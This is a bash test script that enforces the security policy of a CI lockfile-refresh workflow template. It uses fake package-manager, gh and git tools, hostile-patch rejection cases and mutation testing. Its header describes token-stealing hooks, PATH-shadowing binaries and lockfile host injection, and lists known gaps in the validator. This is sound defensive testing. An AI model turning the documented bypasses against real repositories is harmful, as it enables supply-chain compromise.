#!/usr/bin/env bash
# test-deps-cadence-policy.sh — pins the policy of setup-deps' monthly
# lockfile-refresh templates, deps-cadence.template.yml (thin trigger) and
# deps-cadence-impl.template.yml (issue #509).
#
# Every rule below was broken by at least one of the hand copies the template
# replaces, and every one of those defects passes actionlint, because the YAML
# and the shell are valid, just permissive. So this gate asserts the policy
# itself:
#
#   1. ONE credential. No GITHUB_TOKEN and no PAT fallback: every GH_TOKEN is
#      the minted App token, the only secrets read are the two App
#      credentials, and the trigger passes exactly those two (never
#      `secrets: inherit`). A hand copy fell back to GITHUB_TOKEN when its PAT
#      was absent and logged a warning; the PR it opened never fired CI, and
#      the run was green every time.
#   2. A FAILED REFRESH FAILS THE JOB. Executed: the real refresh step runs
#      against a scratch repo with a package manager that exits 1, and an
#      unknown ecosystem in LANES; both must fail the step. Also no
#      `continue-on-error` on any step.
#   3. NO --label. A label the repo lacks makes `gh pr create` fail, which is
#      what stopped a hand copy two months running. No guarded form exists in
#      this version, so any --label / --add-label fails; adding one means
#      setup-deps creating the label and this gate learning the guard.
#   4. git add LIMITED TO THE LANES' FILES. Static: exactly one `git add`, from
#      the recorded pathspec file, and no -A / . / -u / commit -a. Executed: a
#      refresh that also edits a tracked non-lane file and creates an untracked
#      one commits only the lanes' manifests and lockfiles.
#   5. THE SCHEDULE-BEARING FILE REFERENCES ONLY LOCAL WORKFLOWS. A schedule is
#      attributed to whoever last touched its file, so a Dependabot bump of a
#      third-party `uses:` there would re-attribute the cron and it would stop
#      firing silently. The impl carries no `schedule:` of its own.
#   6. PLAIN `gh pr merge --auto`, NO METHOD FLAG (the merge-queue rule), and
#      at least one such call exists. Since impl version 12 (#696) the open-pr
#      step no longer enqueues (executed: it logs no `pr merge` and outputs the
#      url and number); a gate step waits for every check on the PR head and a
#      later step arms auto-merge. THOSE steps are executed by
#      test-auto-merge-policy.sh, which sends a fake gh exactly `pr merge --auto
#      <url>`. The built-in token may now appear in three steps, each a read-only
#      GH_TOKEN: the plan step, the gate (it needs checks: read) and, since impl
#      version 13 (#706), the pusher step (it reads the repository activity
#      API, which needs only contents: read). Since version 13 the enqueue arm is
#      `gh pr merge --auto --match-head-commit "$GATE_SHA" "$PR_URL"`: the head
#      binding is the only flag besides --auto, and it takes no method flag.
#      The App token is minted TWICE, both times in open-pr: before the push
#      (the PR step) and after the gate (id arm_token, for the enqueue and comment
#      steps), so a long wait never runs a token's hour down.
#   7. Nothing moved: exit 0 with a notice and no PR. Executed.
#   9. EPHEMERAL GITHUB-HOSTED RUNNER, LATE MINT, NO TOKEN IN ARGV (version 2,
#      after a security review of #512). The job runs package-manager code and
#      then holds the ORG-WIDE platform-writer App token, so:
#        - runs-on is a GitHub-hosted ubuntu label, never self-hosted and never
#          a render-time fact: a persistent shared runner can carry a
#          PATH-shadowing git/gh/bun/cargo, a global gitconfig hook or
#          credential helper, or a modified tool cache from any earlier job;
#        - the mint step comes AFTER every package-manager step (refresh and
#          report) and before the PR step, and nothing before it reads
#          steps.app_token; earlier reads use the built-in token, whose
#          permissions grant no write, so it cannot serve as a fallback;
#        - executed: a `git` wrapper on PATH logs every git argv in the PR
#          step, and the sentinel token must appear in none of them; a global
#          gitconfig (core.fsmonitor, hooksPath, credential.helper) and a repo
#          pre-commit / pre-push hook that would each dump GH_TOKEN must
#          capture nothing; and the credential helper, run on its own through
#          `git credential fill`, must answer the token from the environment.
#  10. THREE JOBS, AND THE PATCH IS UNTRUSTED (version 3). Static: the refresh
#      job references no secret and mints nothing; the plan job references the
#      secrets only in its presence check; the App token is minted once, in
#      open-pr, after the validate step; open-pr uses only checkout,
#      download-artifact and the token action and runs no package manager.
#      Executed: the refresh and package steps run in one scratch repo, and the
#      validate/apply and PR steps run in a FRESH clone of it, as open-pr does.
#      Hostile patches built in a third clone (a .github/ edit, a rename, a
#      mode change, a symlink, a new file on an allowed path, a binary hunk)
#      must each be rejected with the tree left untouched.
#      CONTENT (impl version 11, #669): the path check alone passed any hunk in
#      an allowed file, so open-pr also applies the patch to a throwaway index
#      and compares each changed file with its base version, before the tree is
#      touched. A bun lane's members are the base manifest's `workspaces` globs
#      (array or { "packages": [...] } form, `!` negation, `*` and `**` only),
#      never the patch's, and never anything under .github/. A package.json
#      may change only version strings in its four dependency maps (same keys;
#      a value must stay a plain range, so a git/URL/file/workspace source, a
#      retargeted `npm:` alias, a leading `.` (npm locks `..` as a link) and a
#      `.tgz`/`.tar`/`.tar.gz` name (npm locks it as `file:`) are refused), and
#      may repeat no key at all: jq keeps the LAST copy of a repeated key, bun
#      the FIRST, so the two read different manifests (the jq --stream leaf
#      count must equal the parsed document's). A pubspec.yaml may change only
#      version constraints in its dependency sections. No changed lane file
#      may hold a NUL byte (a text patch left as .handpatch by its script is
#      how the case is built, since git would write a binary hunk). A lockfile
#      may not name a host, registry or source its base lockfile lacks, and
#      what it writes is checked against an ALLOW-LIST, so a spelling no scan
#      foresaw is refused:
#        package-lock.json  `resolved` hosts (funding URLs are ignored) plus
#                           any `version`/`from` holding `:` or `/`; then
#                           every `resolved` must be an https URL
#                           <prefix>/[@scope/]name/-/file (prefix group lazy,
#                           no % or whitespace or backslash in a segment (npm
#                           turns a backslash into a slash), no leading dot in
#                           a name or scope, `.` and `..` refused as the file)
#                           whose prefix (scheme, host,
#                           registry path) the base already has, or a value
#                           the base holds verbatim; an entry may not lose its
#                           `resolved`; each value of an entry's four
#                           dependency maps is unchanged or a plain or alias
#                           range (a clean install fetches what they name);
#                           the new file holds a `packages` object.
#                           lockfileVersion must be one to four digits, not
#                           below the base's, not below 2.
#        bun.lock           any URL or github/git/file shorthand (the raw
#                           scan, kept), then the file is PARSED: one awk pass
#                           makes base and head strict JSON and refuses a
#                           backslash, an odd quote count and any character
#                           outside a string that could start a comment (bun
#                           accepts comments, and one shifts the quote
#                           pairing); no repeated key; then the head differs
#                           from the base only in version numbers, a
#                           workspace's name, version and four dependency
#                           maps (same set of workspaces), and `packages`
#                           entries that are unchanged, a registry tuple of
#                           exactly [name@semver, "", {any object}, integrity],
#                           or the
#                           base's own git tuple at that key with only its
#                           fragment moved. Any other top-level key must equal
#                           the base's. Cases use bun's REAL git tuple shape
#                           [id, {}, resolved-id, integrity], captured from
#                           bun 1.4.4.
#        pubspec.lock       an allow-list of pub's line shapes (so no YAML
#                           escape, re-indent or flow mapping), URL hosts and
#                           `source:` kinds. The allow-list was run over every
#                           line of the org's real pub lockfiles (none named
#                           here: they are private) before it was committed.
#        Cargo.lock         an allow-list of cargo's line shapes, `source =`
#                           values minus their `#` revision (the `?` query is
#                           kept, so a changed branch or rev is refused), and
#                           URL hosts; also run over real Cargo.lock files.
#      The real captures: bun 1.4.4 (single package, a workspace refresh with
#      workspace:* members and trustedDependencies, and a git tuple; the
#      moved-commit pair swaps in the tuple a real install of an older tag of
#      the same public repository wrote, with the manifest string held
#      constant, since a remote cannot be made to move on demand) and npm 11.20
#      (including a refresh that adds scopes the base lacks).
#      The gate prints its own counts (rejected, benign, mutants), derived from
#      this file, and this header states none, so none can drift.
#      Hostile cases are built in the third clone as above: rejected cases
#      (the first few path-level, the rest content, each asserted by its
#      REASON, not just by rejection), the benign patches that must still apply (every lane type;
#      object-form workspaces; versions bumped as the REAL tools wrote them,
#      captured from bun 1.4.4, npm 11.20 and cargo 1.96 on public packages in
#      scripts/fixtures/deps-cadence/real/, plus a pub lockfile hand-written to
#      pub's format with sdk and transitive entries, since no Flutter is
#      installed), and a no-jq case. The mutate_content mutants each name the
#      case that must kill them. Cost: the unmutated run takes about a minute,
#      so a generic mutation re-runs only the path-level cases and a
#      content mutant only the cases its needle names; shard 0 alone runs the
#      unmutated content cases. Not caught, by design and stated in the
#      template: a lockfile package swapped for another on the same registry,
#      a git commit moving to any commit its source serves (a package-lock git
#      `resolved` whose commit moves is refused, not trusted), integrity
#      hashes, the metadata object inside a bun.lock registry tuple or a
#      moved git tuple, a
#      Cargo.lock path package, glob syntax beyond `*`/`**` (refused), bun
#      `catalog` entries (refused, and named in the message), a base manifest
#      that itself repeats a key, and a base bun.lock that holds a backslash
#      or a comment (every refresh of either is refused), a field or
#      dependency entry REMOVED from a workspace (the loop walks the head's
#      fields only, and a removal fetches nothing new), bun's lockfileVersion
#      and configVersion decreasing; every hostile case asserts a reason, but many assert
#      the generic "a refresh does not write", so a case can be refused by a
#      different guard than the one it targets, which the mutants then catch
#      guard by guard; the host and registry-path backslash exclusions of the
#      npm `resolved` shape have no mutant of their own, because the
#      base-prefix test refuses the same URL (only for a base with no
#      backslash in a `resolved`: with one, the registry-path mutant would
#      accept a new package); the registry-tuple check
#      `(.[2] | type) == "object"` has no mutant or killing case either;
#      a trailing C0 control escape in a package-lock `resolved` file segment
#      (`..\u0001`, `..\u001f`) gets past the `.`/`..` refusal, because `\s`
#      does not match it (npm strips it and fetches under the same base
#      prefix, and the integrity hash must still match); and branches with no
#      committed case because they need a tool or the machine to fail: diff
#      exiting above 1 (now serving only pub and Cargo), awk failing in
#      pub_shape, read-tree failing, and the post-apply re-check (a second
#      copy of rules the path loop already enforces, which cannot fire when
#      that loop works, and runs only before the App token exists).
#      Falsely refused (fails closed, not a missed attack): an npm `npm:name`
#      alias with no version, and a package-lock entry that moved while
#      carrying a non-range value in a dependency map that the base already
#      holds (a base `github:x/y`, say), which that check refuses; a moved
#      entry with plain ranges, or with a git `resolved`, is accepted.
#      The unreachable "no content check exists" arm is killed only through the
#      Cargo.toml mutant.
#  11. A WORKSPACE-ROOT bun lane runs `bun update --recursive` (plain
#      `bun update` there moves only the root's own dependencies). Executed: a
#      fake bun logs its argv.
#   8. The exact-pin report (ported from a consumer's deps-update script): its
#      `bun outdated` table parser against VERBATIM bun 1.4.2 captures in
#      scripts/fixtures/deps-cadence/ (plain, workspaces with the extra column,
#      and coloured, where bun draws columns with U+2502 and wraps cells in ANSI
#      codes), and garbage must parse to nothing. End to end: a stale exact pin
#      is reported, a range is not, a failing `bun outdated` reads "could not
#      evaluate" (never current), and the report step does not depend on
#      whether anything moved.
#  12. THE PUB AND CARGO EXACT-PIN REPORT (version 4, #522) is a SECOND section
#      with its own step, not an extension of the bun and npm one. A consumer
#      (Sassy-Dog/routines, parity/setup-deps-template-strings.tsv) matches the
#      bun and npm section by literal strings, so those five (the heading, the
#      table header and the three outcome sentences) are pinned HERE to stay
#      byte-identical; the new section reuses the table header and two of the
#      sentences and says "No pub or cargo lane declares an exact pin." where
#      the old one says "bun or npm". Same job, same place in the graph: a
#      step in the secret-free refresh job after the bun and npm report, so it
#      is ordered before the mint like every package manager. It appends to
#      the same pins.md (the PR body) and the job summary, runs whether or not
#      anything moved, and writes NOTHING when LANES holds no pub or cargo lane,
#      so a bun- or npm-only repo's report does not change. Newest versions
#      come from tools that need no credential: `flutter pub outdated --json`
#      (the Flutter the job installed from the repo's pin) and, for cargo,
#      `cargo metadata --no-deps` for the declared requirements (offline, and
#      it resolves workspace inheritance, so no hand-parsed TOML) plus
#      `cargo search` for the newest release. `cargo search` was chosen over
#      `cargo info` (cargo 1.82+ only, and a repo may pin an older toolchain)
#      and over the sparse index (yank and prerelease handling to reimplement).
#      Its output is `name = "x.y.z"` lines in relevance order, so the
#      executed check feeds it a PREFIX sibling first (serde_json before
#      serde): taking the first line instead of the exact name reports the
#      wrong "latest". An exact pin is "=x.y.z" in cargo (a bare "x.y.z" is a
#      caret range) and a bare "x.y.z" in pub (a caret is a range). Executed:
#      stale pins are reported in both ecosystems and ranges are not; a failing
#      tool or an unparseable answer is "could not evaluate", never current; a
#      path or git dependency with an exact requirement is not looked up.
#
# 14. THE BARE ignore: HOLDS REPORT (version 6, #524) is a THIRD section with its
#      own step after the pub and cargo one: `### Bare ignore: holds`, the same
#      `| Lane | Package | Resolved | Latest |` shape, appended to pins.md and
#      the job summary and run whether or not anything moved. The two exact-pin
#      sections stay byte-identical (their literals are pinned in 8 and 12). It
#      lists a hold (a `dependency-name` with no `update-types` or `versions`)
#      whose resolved version is behind latest; it reads the holds at RUN time
#      from the checked-out .github/dependabot.yml, with the parser
#      render-cadence.sh injects at the `{{IGNORE_RULES_AWK}}` placeholder
#      (the SAME `IGNORE_RULES_AWK` extract_ignore_rules runs, so there is no
#      hand copy to drift; test-deps-cadence-render.sh pins the injection). A
#      real lookup only for bun, npm, pub and cargo; a hold in any other
#      ecosystem, in a directory no refreshed lane covers, or whose lookup
#      failed is `Could not evaluate (<reason>)`, never current. "Current" is
#      positive, never inferred from a tool's silence (the tools list only what
#      is behind, and bun and npm cover only the package they run in): a hold
#      counts as checked only when a manifest under the lane declares it, and
#      the lookup runs in each declaring manifest's directory, so a workspace
#      member's dependency is evaluated and a typo, a removed or a transitive-
#      only dependency is `not a dependency of this lane`. An entry with
#      several `directories:` is one rule id emitted once per directory, so the
#      holds are never deduplicated by rule id. An npm or pub entry with no
#      current version is not evaluable, npm's JSON `{"error":…}` envelope (a
#      registry or auth failure, exit 1, no rows) is a failed lookup, a hold
#      whose lookup failed in ANY declaring directory is not counted, a
#      manifest owned by a deeper refreshed lane is not the parent's, and bun's
#      `(peer)` / `(optional)` row suffixes are stripped like `(dev)`. Executed with
#      fake tools on a scratch repo: stale holds in two ecosystems listed, a
#      limited hold not, gradle unevaluated, a hand-added hold read, failed
#      lookups unevaluated, no lane unevaluated, no dependabot.yml; and for npm
#      and pub: a multi-directory entry, an absent package, a workspace
#      member's dependency, npm `current: null`, unparseable output, npm's
#      exit 1 with JSON, npm's error envelope, a half-failed multi-directory
#      lookup, a nested lane's manifest, bun peer and optional rows, and a pub
#      entry with no current version, each with a mutation (the half-failed
#      case also kills the existing break-to-continue one). Version 7 (#539)
#      adds the gaps the first review found: empty npm output is `Could not
#      evaluate (npm outdated produced no output)` (npm prints `{}` itself when
#      nothing is outdated, so a `{}` default read a missing npm as current), a
#      crate with several versions in Cargo.lock is compared at the version a
#      workspace member's own dependency edge names (`resolve.nodes[].deps`) and
#      is `Could not evaluate` when that is not exactly one version, and the
#      three branches that had no fixture (a name pattern, a crate not in
#      Cargo.lock, an unreadable `ignore:` file, skipped as root) each have a
#      fixture and a mutant. The routines
#      parity file needs the new heading `### Bare ignore: holds`. Version 8
#      (#548) applies the same empty-npm rule to the bun and npm exact-pin
#      section: `<manifest> (npm outdated produced no output)` joins its
#      existing `**Could not evaluate**` list (fixture plus mutant, no routines
#      literal touched), and the unreadable-`ignore:` mutant sits behind the
#      same `id -u` guard as its fixture, printing a `skipped as root` line, so
#      the gate is green as root rather than red for an environmental reason.
#
# 13. THE OPT-IN CODEGEN WORKFLOW (deps-cadence-codegen.template.yml, #519) is
#      pinned in its own section at the end of this file (cg_static for the
#      template, cg_exec for the blocks it extracts and runs, with its own
#      mutations). The impl-side change it came with is pinned here too: every
#      git call in open-pr passes `nohooks` (template-version 5).
#
# 14. NO BUILT-IN CACHE (#551, impl version 9, codegen version 4). The refresh
#      and regen jobs run on the default branch, and a hosted run's saved
#      `bun-<hash>` entry is restored by the self-hosted CI sharing the repo's
#      cache scope (it broke every PR on francisco). So every `oven-sh/setup-bun`
#      step sets `no-cache: true` and every `actions/setup-node` step sets
#      `package-manager-cache: false`, in every IF arm of both templates, and
#      `subosito/flutter-action` and `dtolnay/rust-toolchain` set no `*cache*:`
#      input. Checked per step by builtin_cache_violations, with a mutant per
#      arm of each template that removes the input.
#
# Vacuous-green guards: each step this gate executes or slices must be found
# (a renamed step would otherwise check nothing), and every mutation must
# change the template, or it proves nothing.
#
# Mutation-proof: each regression above is applied to a copy of a template and
# the whole check must fail on it.
#
# No gh, no network, no actionlint (test-template-actionlint.sh lints the
# renders). git, jq and perl; fake bun / cargo / gh on PATH.
#
# SHARDED WHEN PREFLIGHT RUNS IT IN PARALLEL (#567). This is by far the longest
# gate (about two thirds of the serial run), and ~97% of it is the mutation
# batteries: every `mutate`, `cgmutate` and `cgmutate_impl` call re-runs a whole
# check, ~9 s each. So when PREFLIGHT_JOBS (or CADENCE_POLICY_SHARDS) is above 1
# the script re-runs ITSELF as that many shard processes, each owning every Nth
# mutation call (round-robin, by call order, so the same call is the same
# shard's in every process) and each doing the cheap non-mutation checks too,
# duplicated so no shard depends on another. Shard 0 alone prints the
# non-mutation `ok` lines; a `bad` line is printed by every shard, so a failure
# is never swallowed by one that is not shard 0. The parent prints the shards'
# output in shard order and exits non-zero if any shard did. Nothing about WHAT is
# checked changes: the same checks run, exactly once each per mutation, and a
# shard is a normal run with its own `mktemp -d`. Run standalone (neither variable
# set) it is the old single process. The parent also checks the split itself: each
# shard reports how many mutation calls it saw and ran, and the parent fails unless
# they agree on the total and the ran-counts sum to it (a skipped or duplicated
# call, a missing report), with a self-check of that check on fake reports. The skipped-as-root note is printed by shard 0
# only, like any other non-mutation line.
#
# Wired into scripts/preflight.sh; run directly:
#   bash scripts/test-deps-cadence-policy.sh
set -uo pipefail
export LC_ALL=C

ROOT="$(cd "$(dirname "$0")/.." && pwd)"
TPL_DIR="$ROOT/skills/setup-deps/references/templates"
TRIGGER="$TPL_DIR/deps-cadence.template.yml"
IMPL="$TPL_DIR/deps-cadence-impl.template.yml"
FIX="$ROOT/scripts/fixtures/deps-cadence"
# shellcheck source=lib-builtin-cache.sh
. "$ROOT/scripts/lib-builtin-cache.sh" || { echo "FAIL cannot source lib-builtin-cache.sh"; exit 1; }
WORK="$(mktemp -d)"
trap 'rm -rf "$WORK"' EXIT

fail=0

# --- sharding (see the header) ----------------------------------------------------
SHARDS="${CADENCE_POLICY_SHARDS:-${PREFLIGHT_JOBS:-1}}"
case "$SHARDS" in ''|*[!0-9]*|0) SHARDS=1 ;; esac
[ "$SHARDS" -le 8 ] || SHARDS=8
# shard_coverage_violations <report-dir> <shards> — one reason per line, empty when
# the shards together ran every mutation call exactly once. Each shard writes
# "<calls seen> <calls it ran>"; all must have seen the same total, and what they
# ran must sum to it. A shard that skipped a call, a missing report, or a shard
# that saw a different sequence (a conditional mutate call) are all caught here,
# because the round-robin split is otherwise unverified.
shard_coverage_violations() {
    local d="$1" n="$2" i seen ran total="" sum=0 line
    for ((i = 0; i < n; i++)); do
        if [ ! -s "$d/shard.$i" ]; then echo "shard $i wrote no coverage report"; continue; fi
        line=$(cat "$d/shard.$i"); seen=${line% *}; ran=${line#* }
        case "$seen$ran" in ''|*[!0-9]*) echo "shard $i wrote an unreadable report: $line"; continue ;; esac
        if [ -z "$total" ]; then total=$seen
        elif [ "$seen" != "$total" ]; then echo "shard $i saw $seen mutation calls, the others $total"; fi
        sum=$((sum + ran))
    done
    if [ -n "$total" ] && [ "$sum" != "$total" ]; then
        echo "the shards ran $sum mutation calls in all but each shard saw $total"
    fi
    return 0
}
# Self-check of the check above, with fake reports: the clean split passes and
# each way of losing coverage is flagged (the mutants of this check).
cov_t="$WORK/cov"; mkdir -p "$cov_t"
cov_case() { # <name> <expect: clean|flagged> <report lines for shard 0..2>
    local name="$1" want="$2" i=0 out; shift 2
    rm -f "$cov_t"/shard.*
    for r in "$@"; do [ "$r" = MISSING ] || echo "$r" > "$cov_t/shard.$i"; i=$((i + 1)); done
    out="$(shard_coverage_violations "$cov_t" 3)"
    if [ "$want" = clean ] && [ -z "$out" ]; then :
    elif [ "$want" = flagged ] && [ -n "$out" ]; then :
    else echo "  FAIL shard-coverage check: '$name' expected $want, got: ${out:-nothing}"; fail=1; fi
}
cov_case "even split"                  clean   "10 4" "10 3" "10 3"
cov_case "a shard skipped one call"    flagged "10 4" "10 3" "10 2"
cov_case "a call run twice"            flagged "10 4" "10 4" "10 3"
cov_case "a shard saw another total"   flagged "10 4" "9 3"  "10 3"
cov_case "a shard wrote no report"     flagged "10 4" "10 3" MISSING
cov_case "an unreadable report"        flagged "10 4" "ten 3" "10 3"

if [ -z "${CADENCE_POLICY_SHARD-}" ] && [ "$SHARDS" -gt 1 ]; then
    # shellcheck source=lib-parallel-gates.sh
    . "$ROOT/scripts/lib-parallel-gates.sh"
    mkdir -p "$WORK/report"
    shard_pids=""
    # An interrupted parent takes its shards, and whatever they started, with it.
    trap 'for p in $shard_pids; do pg_killtree "$p"; done; exit 143' INT TERM
    for ((s = 0; s < SHARDS; s++)); do
        CADENCE_POLICY_SHARD=$s CADENCE_POLICY_SHARDS=$SHARDS CADENCE_POLICY_REPORT="$WORK/report/shard.$s" bash "$0" >"$WORK/shard.$s.out" 2>&1 </dev/null &
        shard_pids="$shard_pids $!"
    done
    s=0
    for p in $shard_pids; do
        wait "$p" || fail=1
        cat "$WORK/shard.$s.out"
        s=$((s + 1))
    done
    cov="$(shard_coverage_violations "$WORK/report" "$SHARDS")"
    if [ -n "$cov" ]; then
        while IFS= read -r l; do echo "  FAIL $l"; done <<<"$cov"
        fail=1
    else
        echo "  ok   the $SHARDS shards together ran every mutation call exactly once"
    fi
    exit "$fail"
fi
MUT_SHARD="${CADENCE_POLICY_SHARD:-0}"
MUT_SHARDS="$SHARDS"
mut_seq=0
mut_ran=0
in_mut=0
CONTENT_ONLY=""
MUT_WANT=""
# mut_mine — true when this process owns the next mutation call (call order mod
# shard count), so every process agrees on the split without talking.
mut_mine() {
    local n=$mut_seq; mut_seq=$((mut_seq + 1))
    [ $((n % MUT_SHARDS)) -eq "$MUT_SHARD" ] || return 1
    mut_ran=$((mut_ran + 1))
}

ok()  { if [ "$MUT_SHARD" -eq 0 ] || [ "$in_mut" -eq 1 ]; then echo "  ok   $*"; fi; }
bad() { echo "  FAIL $*"; fail=1; }

for need in git jq perl; do
    command -v "$need" >/dev/null 2>&1 || { echo "test-deps-cadence-policy: $need not on PATH" >&2; exit 1; }
done

REFRESH_STEP="Refresh each lane within its declared ranges"
REPORT_STEP="Report exact pins (bun and npm lanes)"
REPORT2_STEP="Report exact pins (pub and cargo lanes)"
HOLDS_STEP="Report bare ignore holds"
PR_STEP="Open the refresh PR"
GATE_STEP="Wait for every check on the PR head"
PUSHER_STEP="Refuse a head nobody trusted pushed"
PACKAGE_STEP="Package the refresh as a patch"
VALIDATE_STEP="Validate and apply the refresh patch"

# code <file> — the template body (after `---`) without comment-only lines.
# Comments explain the rules in the very words the checks forbid.
code() { sed -n '/^---$/,$p' "$1" | grep -vE '^[[:space:]]*#'; }

# job_block <file> <job> — one job's lines under `jobs:`, comments included.
job_block() {
    awk -v want="  $2:" '
        $0 == want { f = 1; print; next }
        f && /^  [a-z][a-z0-9_-]*:$/ { exit }
        f && /^[a-z]/ { exit }
        f { print }' "$1"
}

# step_block <file> <name> — one step's lines, from `- name:` to the next step.
step_block() {
    awk -v want="      - name: $2" '
        index($0, want) == 1 { f = 1; print; next }
        f && /^      - (name|uses):/ { exit }
        f && /^# \{\{/ { exit }
        f { print }' "$1"
}
# step_run <file> <name> — that step's `run: |` body, dedented.
step_run() {
    awk -v want="      - name: $2" '
        index($0, want) == 1 { step = 1; next }
        step && /^        run: \|$/ { body = 1; next }
        body && /^[[:space:]]*$/ { print ""; next }
        body && !/^          / { exit }
        body { sub(/^          /, ""); print }' "$1"
}

# --- fake tools -------------------------------------------------------------------
BIN="$WORK/bin"
mkdir -p "$BIN"
cat > "$BIN/bun" <<'SH'
#!/usr/bin/env bash
# FAKE_BUN_MODE: ok | fail ; FAKE_BUN_OUTDATED: file to print for `outdated`
printf '%s\n' "$*" >> "${FAKE_BUN_LOG:-/dev/null}"
case "$1" in
    update)
        [ "${FAKE_BUN_MODE:-ok}" = "fail" ] && { echo "error: registry unreachable" >&2; exit 1; }
        printf '{\n  "lockfileVersion": 1,\n  "packages": {\n    "p": ["p@1.0.%s", "", {}, "sha512-AA"],\n  }\n}\n' "$RANDOM" > bun.lock
        [ -f pkg/package.json ] && echo ' ' >> pkg/package.json
        [ -f README.md ] && echo 'touched' >> README.md
        echo 'stray' > new.txt
        exit 0 ;;
    outdated)
        cat "${FAKE_BUN_OUTDATED:-/dev/null}"
        exit "${FAKE_BUN_OUTDATED_RC:-0}" ;;
esac
exit 0
SH
cat > "$BIN/cargo" <<'SH'
#!/usr/bin/env bash
# FAKE_CARGO_METADATA / FAKE_CARGO_SEARCH: files to print for `metadata` /
# `search`; FAKE_CARGO_SEARCH_RC: search's exit status.
case "$1" in
    metadata) cat "${FAKE_CARGO_METADATA:-/dev/null}"; exit "${FAKE_CARGO_METADATA_RC:-0}" ;;
    search)   cat "${FAKE_CARGO_SEARCH:-/dev/null}"; exit "${FAKE_CARGO_SEARCH_RC:-0}" ;;
esac
[ "$1" = "update" ] || exit 0
echo "# bumped" >> Cargo.lock
[ -f src/main.rs ] && echo '// touched' >> src/main.rs
exit 0
SH
cat > "$BIN/npm" <<'SH'
#!/usr/bin/env bash
# FAKE_NPM_DIR: a directory of answers, one file per working directory
# (apps/web -> apps_web_, the repo root -> root); else FAKE_NPM_OUTDATED, a
# file. FAKE_NPM_RC is the exit status (npm outdated exits 1 when it lists any).
if [ "$1" = "outdated" ]; then
    f="${FAKE_NPM_OUTDATED:-/dev/null}"
    if [ -n "${FAKE_NPM_DIR:-}" ]; then
        k="$(git rev-parse --show-prefix | tr / _)"
        f="$FAKE_NPM_DIR/${k:-root}"
    fi
    cat "$f" 2>/dev/null
    exit "${FAKE_NPM_RC:-0}"
fi
exit 0
SH
cat > "$BIN/flutter" <<'SH'
#!/usr/bin/env bash
# FAKE_FLUTTER_OUTDATED: file to print for `pub outdated --json`.
if [ "$1 $2" = "pub outdated" ]; then
    cat "${FAKE_FLUTTER_OUTDATED:-/dev/null}"
    exit "${FAKE_FLUTTER_RC:-0}"
fi
exit 0
SH
cat > "$BIN/gh" <<'SH'
#!/usr/bin/env bash
printf '%s\n' "$*" >> "$FAKE_GH_LOG"
case "$1 $2" in
    "api users/"*) echo 4242 ;;
    "pr create")   echo "https://github.com/o/r/pull/7" ;;
esac
exit 0
SH
# git: the real one, with every argv logged, so a token in argv is visible.
REAL_GIT="$(command -v git)"
cat > "$BIN/git" <<SH
#!/usr/bin/env bash
printf '%s\n' "\$*" >> "\${FAKE_GIT_LOG:-/dev/null}"
exec "$REAL_GIT" "\$@"
SH
chmod +x "$BIN"/*
SENTINEL="ghs_SENTINELtoken9f3a"

# gh_shell <script> [env…] — run a step body the way GitHub does.
gh_shell() { local s="$1"; shift; env "$@" PATH="$BIN:$PATH" bash --noprofile --norc -eo pipefail "$s"; }

# new_repo <dir> — a committed scratch repo: a bun lane at web/ (with a
# workspace member and a tracked non-lane file) and a cargo lane at the root.
new_repo() {
    local d="$1"
    mkdir -p "$d/web/pkg" "$d/src"
    (
        cd "$d" || exit 1
        git init -q -b main
        git config user.name t; git config user.email t@example.com
        echo '{"name":"web","workspaces":["pkg"],"dependencies":{"is-number":"6.0.0","left-pad":"^1.1.0"},"devDependencies":{"kind-of":"=6.0.3"}}' > web/package.json
        printf '{\n  "lockfileVersion": 1,\n  "packages": {\n  }\n}\n' > web/bun.lock
        echo '{"name":"pkg"}' > web/pkg/package.json
        echo 'readme' > web/README.md
        echo '[package]' > Cargo.toml
        echo 'lock' > Cargo.lock
        echo 'fn main() {}' > src/main.rs
        mkdir -p .github/workflows web/sym
        echo 'name: ci' > .github/workflows/ci.yml
        ln -s ../package.json web/sym/package.json
        git add -A && git commit -qm init
    )
}

# --- the check -------------------------------------------------------------------
# check_static <trigger> <impl> — static checks (lines 1..797).
check_static() {
    local trig="$1" impl="$2" rc=0 c line n out

    # 1. one WRITE credential. The built-in token may only read: it appears
    #    solely as the plan step's GH_TOKEN, and the permissions grant no write.
    c="$(code "$impl")"
    if grep -qE 'GITHUB_TOKEN' <<<"$c"; then
        echo "impl reads GITHUB_TOKEN outside a comment (no fallback credential)"; rc=1
    fi
    if grep -qE ':[[:space:]]*write([[:space:]]|$)' <<<"$c"; then
        echo "impl permissions grant the built-in token write"; rc=1
    fi

    # 14. NO BUILT-IN CACHE (#551). The refresh job runs on the default branch, and
    #     a hosted run's saved `bun-<hash>` entry is restored by the self-hosted
    #     CI that shares the repo's cache scope (it broke every PR on francisco).
    out="$(builtin_cache_violations "$impl" 2 2)" || {
        while IFS= read -r line; do echo "impl: built-in cache not disabled ($line)"; done <<<"$out"
        rc=1
    }

    # 10 (static). secrets only in the plan job's presence check and open-pr;
    # one mint, in open-pr; open-pr runs nothing but git, gh and three actions.
    local jplan jrefresh jopen
    jplan="$(job_block "$impl" plan | grep -vE '^[[:space:]]*#')"
    jrefresh="$(job_block "$impl" refresh | grep -vE '^[[:space:]]*#')"
    jopen="$(job_block "$impl" open-pr | grep -vE '^[[:space:]]*#')"
    if [ -z "$jplan" ] || [ -z "$jrefresh" ] || [ -z "$jopen" ]; then
        echo "could not slice the plan, refresh and open-pr jobs (renamed?)"; rc=1
    fi
    if grep -qE 'secrets\.|create-github-app-token|app_token' <<<"$jrefresh"; then
        echo "the refresh job references a secret or the App token; it runs package managers and must hold neither"; rc=1
    fi
    if grep -qE 'create-github-app-token|app_token' <<<"$jplan"; then
        echo "the plan job mints or reads the App token"; rc=1
    fi
    if [ "$(grep -cE 'secrets\.' <<<"$jplan")" -ne "$(grep -cE 'secrets\.' <<<"$(step_block "$impl" "Require the app credentials")")" ]; then
        echo "the plan job references a secret outside its presence check"; rc=1
    fi
    if [ "$(grep -cE 'actions/create-github-app-token@' <<<"$c")" -ne 2 ] || [ "$(grep -cE 'actions/create-github-app-token@' <<<"$jopen")" -ne 2 ]; then
        echo "the App token must be minted exactly twice, both in open-pr (before the push, and after the all-checks gate for the enqueue)"; rc=1
    fi
    local u
    while IFS= read -r u; do
        [ -n "$u" ] || continue
        case "$u" in
            actions/checkout@*|actions/download-artifact@*|actions/create-github-app-token@*) ;;
            *) echo "open-pr uses '$u'; it may use only checkout, download-artifact and the token action"; rc=1 ;;
        esac
    done < <(sed -nE 's/^[[:space:]]*(- )?uses:[[:space:]]*([^[:space:]]+).*/\2/p' <<<"$jopen")
